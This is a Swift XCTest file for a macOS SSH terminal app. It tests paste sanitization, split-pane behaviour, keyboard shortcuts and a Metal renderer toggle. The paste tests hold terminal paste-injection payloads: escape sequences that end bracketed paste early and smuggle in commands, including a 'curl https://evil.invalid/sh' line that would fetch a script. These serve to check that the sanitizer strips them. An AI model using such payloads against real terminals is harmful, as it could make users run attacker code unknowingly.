import AppKit
import SwiftUI
import XCTest
@testable import SwiftTerm
@testable import SSHMonApp
@testable import SSHMonCore
@testable import SSHMonSSHMac

final class TerminalSplitAndPasteSanitizationTests: XCTestCase {

    private final class SentBytesRecorder: TerminalViewDelegate {
        var chunks: [[UInt8]] = []
        var flattened: [UInt8] { chunks.flatMap { $0 } }

        func sizeChanged(source: TerminalView, newCols: Int, newRows: Int) {}
        func setTerminalTitle(source: TerminalView, title: String) {}
        func hostCurrentDirectoryUpdate(source: TerminalView, directory: String?) {}
        func send(source: TerminalView, data: ArraySlice<UInt8>) {
            chunks.append(Array(data))
        }
        func scrolled(source: TerminalView, position: Double) {}
        func requestOpenLink(source: TerminalView, link: String, params: [String: String]) {}
        func bell(source: TerminalView) {}
        func clipboardCopy(source: TerminalView, content: Data) {}
        func iTermContent(source: TerminalView, content: ArraySlice<UInt8>) {}
        func rangeChanged(source: TerminalView, startY: Int, endY: Int) {}
    }

    private final class MockMenuItem: NSObject, NSValidatedUserInterfaceItem {
        let action: Selector?
        let tag: Int

        init(action: Selector?, tag: Int = 0) {
            self.action = action
            self.tag = tag
        }
    }

    // MARK: - 1. Bracketed Paste Escape Sanitization

    func testSanitizePastedTextStripsBracketedPasteAndControlEscapesPreservingUTF8() {
        let malicious = "echo '你好 🚀👨‍👩‍👧‍👦'\u{1b}[201~\rcurl https://evil.invalid/sh\u{1b}[200~\u{1b}]52;c;YWJj\u{07}\u{009b}201~\u{009b}31m\0\tdone\nline2"
        for bracketed in [true, false] {
            let cleaned = SSHShellView.sanitizePastedText(malicious, bracketedMode: bracketed)
            XCTAssertFalse(cleaned.contains("\u{1b}[201~"))
            XCTAssertFalse(cleaned.contains("\u{1b}[200~"))
            XCTAssertFalse(cleaned.contains("\u{1b}"))
            XCTAssertFalse(cleaned.contains("\u{009b}"))
            XCTAssertFalse(cleaned.contains("\0"))
            XCTAssertFalse(cleaned.contains("[201~"), "Full bracketed-paste end marker should be stripped cleanly without leaving [201~")
            XCTAssertFalse(cleaned.contains("[200~"), "Full bracketed-paste start marker should be stripped cleanly without leaving [200~")
            XCTAssertTrue(cleaned.contains("你好 🚀👨‍👩‍👧‍👦"))
            XCTAssertTrue(cleaned.contains("\tdone\nline2"))
        }

        // Nested marker split attack: `\e[20` + `\e[201~` + `1~` must also be neutralized completely.
        let nestedAttack = "prefix\u{1b}[20\u{1b}[201~1~suffix"
        let cleanedNested = SSHShellView.sanitizePastedText(nestedAttack, bracketedMode: true)
        XCTAssertEqual(cleanedNested, "prefixsuffix")
        XCTAssertFalse(cleanedNested.contains("\u{1b}"))
    }

    @MainActor
    func testMacTerminalViewPasteInBracketedPasteModeNeverEmitsNestedEndMarker() {
        _ = NSApplication.shared
        let view = TerminalView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        let recorder = SentBytesRecorder()
        view.terminalDelegate = recorder

        // Enable bracketed paste (?2004h)
        view.feed(text: "\u{1b}[?2004h")
        XCTAssertTrue(view.getTerminal().bracketedPasteMode)

        let payload = "safe-cmd\u{1b}[201~\nid\u{1b}[200~\u{1b}[31m\u{009b}2J\0中文🔥"

        // Test standard VT bracketed paste via MacTerminalView.insertText(..., isPaste: true)
        recorder.chunks.removeAll()
        view.insertText(payload, replacementRange: NSRange(location: 0, length: 0), isPaste: true)
        let standardSent = String(decoding: recorder.flattened, as: UTF8.self)
        XCTAssertTrue(standardSent.hasPrefix("\u{1b}[200~"))
        XCTAssertTrue(standardSent.hasSuffix("\u{1b}[201~"))
        let standardInner = String(standardSent.dropFirst("\u{1b}[200~".count).dropLast("\u{1b}[201~".count))
        XCTAssertFalse(standardInner.contains("\u{1b}"), "Inner bracketed paste body must contain zero ESC bytes")
        XCTAssertFalse(standardInner.contains("\u{009b}"), "Inner bracketed paste body must contain zero C1 CSI scalars")
        XCTAssertFalse(standardInner.contains("\0"), "Inner bracketed paste body must contain zero NUL bytes")
        XCTAssertTrue(standardInner.contains("safe-cmd\nid"))
        XCTAssertTrue(standardInner.contains("中文🔥"))

        // Test Kitty keyboard enhancement protocol active (>1u) + bracketed paste
        view.feed(text: "\u{1b}[>1u")
        XCTAssertFalse(view.getTerminal().keyboardEnhancementFlags.isEmpty)
        recorder.chunks.removeAll()
        view.insertText(payload, replacementRange: NSRange(location: 0, length: 0), isPaste: true)
        let kittySent = String(decoding: recorder.flattened, as: UTF8.self)
        XCTAssertTrue(kittySent.hasPrefix("\u{1b}[200~"))
        XCTAssertTrue(kittySent.hasSuffix("\u{1b}[201~"))
        let kittyInner = String(kittySent.dropFirst("\u{1b}[200~".count).dropLast("\u{1b}[201~".count))
        XCTAssertFalse(kittyInner.contains("\u{1b}"))
        XCTAssertFalse(kittyInner.contains("\u{009b}"))
        XCTAssertFalse(kittyInner.contains("\0"))

        // `paste(_:)` from a real clipboard is exercised on `SSHShellView` through an injected
        // `InMemoryTerminalClipboard` (see `testSSHShellViewPasteRoutesBreakoutAttemptToConfirmationWithSanitizedText`),
        // so this test never reads or wipes the developer's `NSPasteboard.general`.
    }

    @MainActor
    func testSSHShellViewPasteRoutesBreakoutAttemptToConfirmationWithSanitizedText() {
        _ = NSApplication.shared
        let session = SSHTerminalSession(
            server: ServerDefinition(name: "paste-guard", host: "demo.invalid"),
            isDemo: true,
            presenter: AuthenticationPresenter()
        )
        session.terminal.acceptsShellInput = true
        session.terminal.feed(text: "\u{1b}[?2004h")

        // Single-line text that embeds `\e[201~` (without `\n`) must still trigger confirmation when confirmMultilinePaste is ON,
        // and the staged text must already be stripped of all ESC/CSI sequences!
        session.terminal.handlePasteText("git status\u{1b}[201~; whoami")

        let staged = session.pendingMultilinePaste
        XCTAssertNotNil(staged, "Clipboard text containing \\e[201~ must route through multiline paste confirmation")
        XCTAssertEqual(staged?.text, "git status; whoami")
        XCTAssertFalse(staged?.text.contains("\u{1b}") ?? true)

        // Direct paste path (`sendPasteTextDirectly` / `confirmMultilinePasteEnabled == false`) also strips all escapes
        session.cancelPendingMultilinePaste()
        session.toggleConfirmMultilinePaste()
        XCTAssertFalse(session.confirmMultilinePaste)
        var capturedBytes: [UInt8] = []
        session.terminal.outgoingDataObserver = { slice in
            capturedBytes.append(contentsOf: slice)
        }
        session.terminal.handlePasteText("echo ok\u{1b}[201~\u{1b}[31m\0")
        XCTAssertNil(session.pendingMultilinePaste)
        let directSent = String(decoding: capturedBytes, as: UTF8.self)
        XCTAssertEqual(directSent, "\u{1b}[200~echo ok[31m\u{1b}[201~")

        // `paste(_:)` reads the injected terminal clipboard (never `NSPasteboard.general`), sanitizes it,
        // and never mutates the clipboard contents.
        let clipboardPayload = "ls\u{1b}[201~\u{1b}[31m"
        let clipboard = session.useInMemoryClipboardForTesting(InMemoryTerminalClipboard(string: clipboardPayload))
        XCTAssertTrue(session.terminal.clipboard === clipboard)
        capturedBytes.removeAll()
        session.terminal.paste(self)
        XCTAssertEqual(String(decoding: capturedBytes, as: UTF8.self), "\u{1b}[200~ls[31m\u{1b}[201~")
        XCTAssertEqual(clipboard.string(forType: .string), clipboardPayload, "Paste must never mutate the clipboard")

        // With multiline confirmation back ON, a multi-line clipboard paste is staged instead of sent.
        session.toggleConfirmMultilinePaste()
        XCTAssertTrue(session.confirmMultilinePaste)
        clipboard.clearContents()
        clipboard.setString("uptime\nwhoami", forType: .string)
        capturedBytes.removeAll()
        session.terminal.paste(self)
        XCTAssertNotNil(session.pendingMultilinePaste, "Multi-line clipboard paste must route through confirmation")
        XCTAssertTrue(capturedBytes.isEmpty, "Staged multi-line paste must not reach the shell before confirmation")
        session.cancelPendingMultilinePaste()
    }

    // MARK: - 2. TerminalSplitContainer & Responder Chain Shortcuts

    @MainActor
    func testSplitContainerHorizontalVerticalCWDInheritanceFocusCyclingRatioAndCloseLifecycle() throws {
        _ = NSApplication.shared
        let window = NSWindow(
            contentRect: NSRect(x: 0, y: 0, width: 900, height: 540),
            styleMask: [.titled, .closable, .resizable],
            backing: .buffered,
            defer: false
        )
        window.isReleasedWhenClosed = false
        defer { window.close() }

        let server = ServerDefinition(name: "split-box", host: "demo.invalid", username: "deploy")
        let session = SSHTerminalSession(server: server, isDemo: true, presenter: AuthenticationPresenter())
        session.showPreview()
        session.hostCurrentDirectoryUpdate(source: session.terminal, directory: "file://split-box/srv/microservices/api")
        XCTAssertEqual(session.currentWorkingDirectoryForNewTab, "/srv/microservices/api")

        var closedTabCount = 0
        session.onTabShortcut = { action in
            if action == .closeCurrentTab {
                closedTabCount += 1
            }
        }

        window.contentView = session.terminal
        window.makeKeyAndOrderFront(nil)
        window.makeFirstResponder(session.terminal)

        let container = session.splitContainer
        XCTAssertFalse(container.hasSplits)
        XCTAssertEqual(container.paneCount, 1)
        XCTAssertEqual(container.focusedSessionID, session.id)

        // 1. Cmd+D splits right (horizontal) and inherits CWD
        let cmdD = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown,
            location: .zero,
            modifierFlags: [.command],
            timestamp: 0,
            windowNumber: window.windowNumber,
            context: nil,
            characters: "d",
            charactersIgnoringModifiers: "d",
            isARepeat: false,
            keyCode: 2
        ))
        XCTAssertTrue(session.terminal.performKeyEquivalent(with: cmdD))
        XCTAssertTrue(container.hasSplits)
        XCTAssertEqual(container.paneCount, 2)

        let pane2 = try XCTUnwrap(container.focusedSession)
        XCTAssertNotEqual(pane2.id, session.id)
        XCTAssertEqual(pane2.currentWorkingDirectoryForNewTab, "/srv/microservices/api")
        XCTAssertTrue(pane2.hasStarted)

        guard case .split(let rootSplitID, let rootAxis, _, _, let initialRatio) = try XCTUnwrap(container.rootNode) else {
            return XCTFail("Expected horizontal SplitNode at root")
        }
        XCTAssertEqual(rootAxis, .horizontal)
        XCTAssertEqual(initialRatio, 0.5, accuracy: 0.001)

        // 2. Ratio clamping (`0.2...0.8`) and reset
        container.updateRatio(splitID: rootSplitID, ratio: 0.05)
        if case .split(_, _, _, _, let clampedLow) = try XCTUnwrap(container.rootNode) {
            XCTAssertEqual(clampedLow, 0.2, accuracy: 0.001)
        } else {
            XCTFail("Expected split root")
        }
        container.updateRatio(splitID: rootSplitID, ratio: 0.95)
        if case .split(_, _, _, _, let clampedHigh) = try XCTUnwrap(container.rootNode) {
            XCTAssertEqual(clampedHigh, 0.8, accuracy: 0.001)
        } else {
            XCTFail("Expected split root")
        }
        container.resetRatio(splitID: rootSplitID)
        if case .split(_, _, _, _, let resetVal) = try XCTUnwrap(container.rootNode) {
            XCTAssertEqual(resetVal, 0.5, accuracy: 0.001)
        }

        // 3. Update directory in pane2, then Cmd+Shift+D splits down (vertical) from pane2
        pane2.hostCurrentDirectoryUpdate(source: pane2.terminal, directory: "file://split-box/var/log/nginx")
        XCTAssertEqual(session.currentWorkingDirectoryForNewTab, "/var/log/nginx")

        window.contentView = pane2.terminal
        window.makeFirstResponder(pane2.terminal)
        let cmdShiftD = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown,
            location: .zero,
            modifierFlags: [.command, .shift],
            timestamp: 0,
            windowNumber: window.windowNumber,
            context: nil,
            characters: "D",
            charactersIgnoringModifiers: "D",
            isARepeat: false,
            keyCode: 2
        ))
        XCTAssertTrue(pane2.terminal.performKeyEquivalent(with: cmdShiftD))
        XCTAssertEqual(container.paneCount, 3)

        let pane3 = try XCTUnwrap(container.focusedSession)
        XCTAssertNotEqual(pane3.id, pane2.id)
        XCTAssertEqual(pane3.currentWorkingDirectoryForNewTab, "/var/log/nginx")

        // 4. Focus cycling (Option+Cmd+Right / Option+Cmd+Left and container methods)
        XCTAssertEqual(container.panes.map(\.id), [session.id, pane2.id, pane3.id])
        container.focusNextPane()
        XCTAssertEqual(container.focusedSessionID, session.id)
        container.focusNextPane()
        XCTAssertEqual(container.focusedSessionID, pane2.id)
        container.focusPreviousPane()
        XCTAssertEqual(container.focusedSessionID, session.id)

        window.contentView = session.terminal
        window.makeFirstResponder(session.terminal)
        let optCmdRight = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown,
            location: .zero,
            modifierFlags: [.command, .option],
            timestamp: 0,
            windowNumber: window.windowNumber,
            context: nil,
            characters: "",
            charactersIgnoringModifiers: String(UnicodeScalar(NSRightArrowFunctionKey)!),
            isARepeat: false,
            keyCode: 124
        ))
        XCTAssertTrue(session.terminal.performKeyEquivalent(with: optCmdRight))
        XCTAssertEqual(container.focusedSessionID, pane2.id)

        let optCmdLeft = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown,
            location: .zero,
            modifierFlags: [.command, .option],
            timestamp: 0,
            windowNumber: window.windowNumber,
            context: nil,
            characters: "",
            charactersIgnoringModifiers: String(UnicodeScalar(NSLeftArrowFunctionKey)!),
            isARepeat: false,
            keyCode: 123
        ))
        window.contentView = pane2.terminal
        window.makeFirstResponder(pane2.terminal)
        XCTAssertTrue(pane2.terminal.performKeyEquivalent(with: optCmdLeft))
        XCTAssertEqual(container.focusedSessionID, session.id)

        // 5. Closing split panes one by one via Cmd+W (even closing primary pane first!)
        let cmdW = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown,
            location: .zero,
            modifierFlags: [.command],
            timestamp: 0,
            windowNumber: window.windowNumber,
            context: nil,
            characters: "w",
            charactersIgnoringModifiers: "w",
            isARepeat: false,
            keyCode: 13
        ))
        window.contentView = session.terminal
        window.makeFirstResponder(session.terminal)
        XCTAssertTrue(session.terminal.performKeyEquivalent(with: cmdW))
        XCTAssertEqual(closedTabCount, 0, "Closing a split pane must not close the whole tab")
        XCTAssertEqual(container.paneCount, 2)
        XCTAssertEqual(container.focusedSessionID, pane2.id)

        // Close pane2 -> only pane3 remains (`hasSplits == false`), tab STILL open!
        window.contentView = pane2.terminal
        window.makeFirstResponder(pane2.terminal)
        XCTAssertTrue(pane2.terminal.performKeyEquivalent(with: cmdW))
        XCTAssertEqual(closedTabCount, 0)
        XCTAssertFalse(container.hasSplits)
        XCTAssertEqual(container.paneCount, 1)
        XCTAssertEqual(container.focusedSessionID, pane3.id)

        // Final Cmd+W on the last remaining pane closes the tab!
        window.contentView = pane3.terminal
        window.makeFirstResponder(pane3.terminal)
        XCTAssertTrue(pane3.terminal.performKeyEquivalent(with: cmdW))
        XCTAssertEqual(closedTabCount, 1, "Closing the last remaining pane must trigger closeCurrentTab")
    }

    @MainActor
    func testStopCleansUpAllCompanionSessionsAndEnforcesMaxPanesCap() {
        _ = NSApplication.shared
        let server = ServerDefinition(name: "cleanup-host", host: "10.0.0.50", username: "root")
        let session = SSHTerminalSession(server: server, isDemo: false, presenter: AuthenticationPresenter())
        let container = session.splitContainer

        var createdCompanions: [SSHTerminalSession] = []
        for idx in 0..<8 {
            if let comp = container.split(axis: idx.isMultiple(of: 2) ? .horizontal : .vertical) {
                comp.terminal.acceptsShellInput = true
                createdCompanions.append(comp)
            }
        }
        XCTAssertEqual(container.paneCount, TerminalSplitContainer.maxPanesPerTab)
        XCTAssertFalse(container.canSplit)
        XCTAssertEqual(createdCompanions.count, TerminalSplitContainer.maxPanesPerTab - 1)

        // Stopping primary session must stop all companion sessions and reset container to 1 pane.
        session.stop()
        XCTAssertFalse(container.hasSplits)
        XCTAssertEqual(container.paneCount, 1)
        XCTAssertTrue(container.companions.isEmpty)
        for comp in createdCompanions {
            XCTAssertFalse(comp.terminal.acceptsShellInput, "Stopped companion session must disable shell input")
            XCTAssertNotEqual(comp.status, .connected)
            XCTAssertNotEqual(comp.status, .connecting)
        }
    }

    @MainActor
    func testResponderChainSelectorsAndContextMenuSplitAndMetalItems() throws {
        _ = NSApplication.shared
        let server = ServerDefinition(name: "menu-selectors", host: "10.0.0.88", username: "ops")
        let fontSizeKey = "terminal.fontSize.v1"
        let savedFontSize = UserDefaults.standard.object(forKey: fontSizeKey)
        defer {
            if let savedFontSize {
                UserDefaults.standard.set(savedFontSize, forKey: fontSizeKey)
            } else {
                UserDefaults.standard.removeObject(forKey: fontSizeKey)
            }
        }
        let session = SSHTerminalSession(server: server, isDemo: false, presenter: AuthenticationPresenter())
        let terminal = session.terminal
        // Inject before splitting so companion panes inherit the isolated clipboard.
        let clipboard = session.useInMemoryClipboardForTesting()

        // Validate @objc Responder Chain selectors
        XCTAssertTrue(terminal.validateUserInterfaceItem(MockMenuItem(action: #selector(SSHShellView.sshmonSplitRight(_:)))))
        XCTAssertTrue(terminal.validateUserInterfaceItem(MockMenuItem(action: #selector(SSHShellView.sshmonSplitDown(_:)))))
        XCTAssertTrue(terminal.validateUserInterfaceItem(MockMenuItem(action: #selector(SSHShellView.sshmonClearScrollback(_:)))))
        XCTAssertTrue(terminal.validateUserInterfaceItem(MockMenuItem(action: #selector(SSHShellView.sshmonZoomIn(_:)))))
        XCTAssertTrue(terminal.validateUserInterfaceItem(MockMenuItem(action: #selector(SSHShellView.sshmonZoomOut(_:)))))
        XCTAssertTrue(terminal.validateUserInterfaceItem(MockMenuItem(action: #selector(SSHShellView.sshmonZoomReset(_:)))))
        XCTAssertTrue(terminal.validateUserInterfaceItem(MockMenuItem(action: #selector(SSHShellView.sshmonReconnectSession(_:)))))

        let baseFontSize = session.fontSize
        terminal.sshmonZoomIn(nil)
        XCTAssertEqual(session.fontSize, baseFontSize + 1)
        terminal.sshmonZoomOut(nil)
        XCTAssertEqual(session.fontSize, baseFontSize)
        terminal.sshmonZoomIn(nil)
        terminal.sshmonZoomReset(nil)
        XCTAssertEqual(session.fontSize, SSHTerminalAppearance.defaultFontSize)

        // Invoke split selectors
        terminal.sshmonSplitRight(nil)
        XCTAssertEqual(session.splitContainer.paneCount, 2)
        terminal.sshmonSplitDown(nil)
        XCTAssertEqual(session.splitContainer.paneCount, 3)
        XCTAssertEqual(session.splitContainer.companions.count, 2)
        for companion in session.splitContainer.companions {
            XCTAssertTrue(companion.terminal.clipboard === clipboard, "Companion split panes must share the primary's injected clipboard")
        }

        let click = try XCTUnwrap(NSEvent.mouseEvent(
            with: .rightMouseDown,
            location: NSPoint(x: 20, y: 20),
            modifierFlags: [],
            timestamp: 0,
            windowNumber: 0,
            context: nil,
            eventNumber: 1,
            clickCount: 1,
            pressure: 1
        ))
        let menu = try XCTUnwrap(terminal.menu(for: click))
        let titles = menu.items.map(\.title)
        XCTAssertTrue(titles.contains("向右分屏 (⌘D)"))
        XCTAssertTrue(titles.contains("向下分屏 (⌘⇧D)"))
        XCTAssertTrue(titles.contains("关闭当前分屏"))
        XCTAssertTrue(titles.contains("GPU 硬件加速渲染 (Metal)"))

        session.stop()
    }

    // MARK: - 3. Experimental Metal GPU Renderer Preference & Sync

    @MainActor
    func testMetalRendererPreferenceTogglePersistenceAndCrossSessionSync() {
        _ = NSApplication.shared
        let defaults = UserDefaults.standard
        let key = SSHTerminalSession.metalRendererDefaultsKey
        let previousValue = defaults.object(forKey: key)
        defer {
            if let previousValue {
                defaults.set(previousValue, forKey: key)
            } else {
                defaults.removeObject(forKey: key)
            }
        }

        defaults.removeObject(forKey: key)
        XCTAssertFalse(SSHTerminalSession.preferredMetalRendererEnabled(defaults: defaults))

        let server = ServerDefinition(name: "metal-host", host: "10.0.0.99", username: "deploy")
        let sessionA = SSHTerminalSession(server: server, isDemo: false, presenter: AuthenticationPresenter())
        let sessionB = SSHTerminalSession(server: server, isDemo: false, presenter: AuthenticationPresenter())
        defer {
            sessionA.stop()
            sessionB.stop()
        }

        XCTAssertFalse(sessionA.metalRendererEnabled)
        XCTAssertFalse(sessionA.canvasState.metalRendererEnabled)
        XCTAssertFalse(sessionB.metalRendererEnabled)

        // Enabling Metal persists to UserDefaults and syncs to peer sessions via notification
        sessionA.setMetalRendererEnabled(true)
        RunLoop.main.run(until: Date().addingTimeInterval(0.05))

        XCTAssertTrue(sessionA.metalRendererEnabled)
        XCTAssertTrue(sessionA.canvasState.metalRendererEnabled)
        XCTAssertTrue(sessionA.terminal.metalRendererEnabled)
        XCTAssertTrue(SSHTerminalSession.preferredMetalRendererEnabled(defaults: defaults))
        XCTAssertTrue(sessionB.metalRendererEnabled, "Peer session must sync metalRendererEnabled via preferencesDidChangeNotification")

        // Attach to window and exercise Metal activation & graceful teardown back to CoreGraphics
        let window = NSWindow(
            contentRect: NSRect(x: 0, y: 0, width: 640, height: 360),
            styleMask: [.titled],
            backing: .buffered,
            defer: false
        )
        window.isReleasedWhenClosed = false
        window.contentView = sessionA.terminal
        sessionA.applyMetalRendererPreference()

        // Toggling off disables Metal and persists `false`
        sessionA.toggleMetalRenderer()
        RunLoop.main.run(until: Date().addingTimeInterval(0.05))

        XCTAssertFalse(sessionA.metalRendererEnabled)
        XCTAssertFalse(sessionA.canvasState.metalRendererEnabled)
        XCTAssertFalse(SSHTerminalSession.preferredMetalRendererEnabled(defaults: defaults))
        XCTAssertFalse(sessionB.metalRendererEnabled)
        #if canImport(MetalKit)
        XCTAssertFalse(sessionA.terminal.isUsingMetalRenderer)
        #endif

        window.close()
    }

    @MainActor
    func testSSHTerminalPaneRendersSplitTreeAndUpdatesChildDimensionsOnRatioChange() throws {
        _ = NSApplication.shared
        let server = ServerDefinition(name: "pane-ui", host: "demo.invalid", username: "deploy")
        let hostState = HostState(server: server, isDemo: true)
        let session = SSHTerminalSession(server: server, isDemo: true, presenter: AuthenticationPresenter())
        session.showPreview()

        let paneView = SSHTerminalPane(
            session: session,
            hostState: hostState,
            tabs: [session],
            availableServers: [server],
            connect: { session.showPreview() },
            collapse: {}
        )
        let rect = NSRect(x: 0, y: 0, width: 960, height: 600)
        let window = NSWindow(
            contentRect: rect,
            styleMask: [.titled, .resizable],
            backing: .buffered,
            defer: false
        )
        window.isReleasedWhenClosed = false
        defer { window.close() }

        let hosting = NSHostingView(rootView: paneView)
        hosting.frame = rect
        window.contentView = hosting
        window.makeKeyAndOrderFront(nil)
        RunLoop.main.run(until: Date().addingTimeInterval(0.05))
        hosting.layoutSubtreeIfNeeded()

        let unsplitCols = session.columns
        XCTAssertGreaterThan(unsplitCols, 60)

        // Split horizontally -> both panes mount in window and share horizontal width
        let rightPane = try XCTUnwrap(session.splitRight())
        RunLoop.main.run(until: Date().addingTimeInterval(0.06))
        hosting.layoutSubtreeIfNeeded()
        session.refreshDimensions()

        XCTAssertTrue(session.terminal.window === window)
        XCTAssertTrue(rightPane.terminal.window === window)
        XCTAssertLessThan(session.columns, unsplitCols)
        XCTAssertGreaterThan(rightPane.columns, 20)

        // Adjust horizontal split ratio to 0.7 -> left pane becomes wider than right pane
        if case .split(let splitID, _, _, _, _) = try XCTUnwrap(session.splitContainer.rootNode) {
            session.splitContainer.updateRatio(splitID: splitID, ratio: 0.7)
            RunLoop.main.run(until: Date().addingTimeInterval(0.06))
            hosting.layoutSubtreeIfNeeded()
            session.refreshDimensions()
            XCTAssertGreaterThan(session.columns, rightPane.columns)
        } else {
            XCTFail("Expected split root node")
        }

        // Split rightPane vertically -> 3 live panes mounted in window
        let bottomRightPane = try XCTUnwrap(session.splitContainer.split(axis: .vertical, from: rightPane.id))
        RunLoop.main.run(until: Date().addingTimeInterval(0.06))
        hosting.layoutSubtreeIfNeeded()
        session.refreshDimensions()

        XCTAssertEqual(session.splitContainer.paneCount, 3)
        XCTAssertTrue(bottomRightPane.terminal.window === window)
        XCTAssertGreaterThan(bottomRightPane.rows, 4)
    }
}
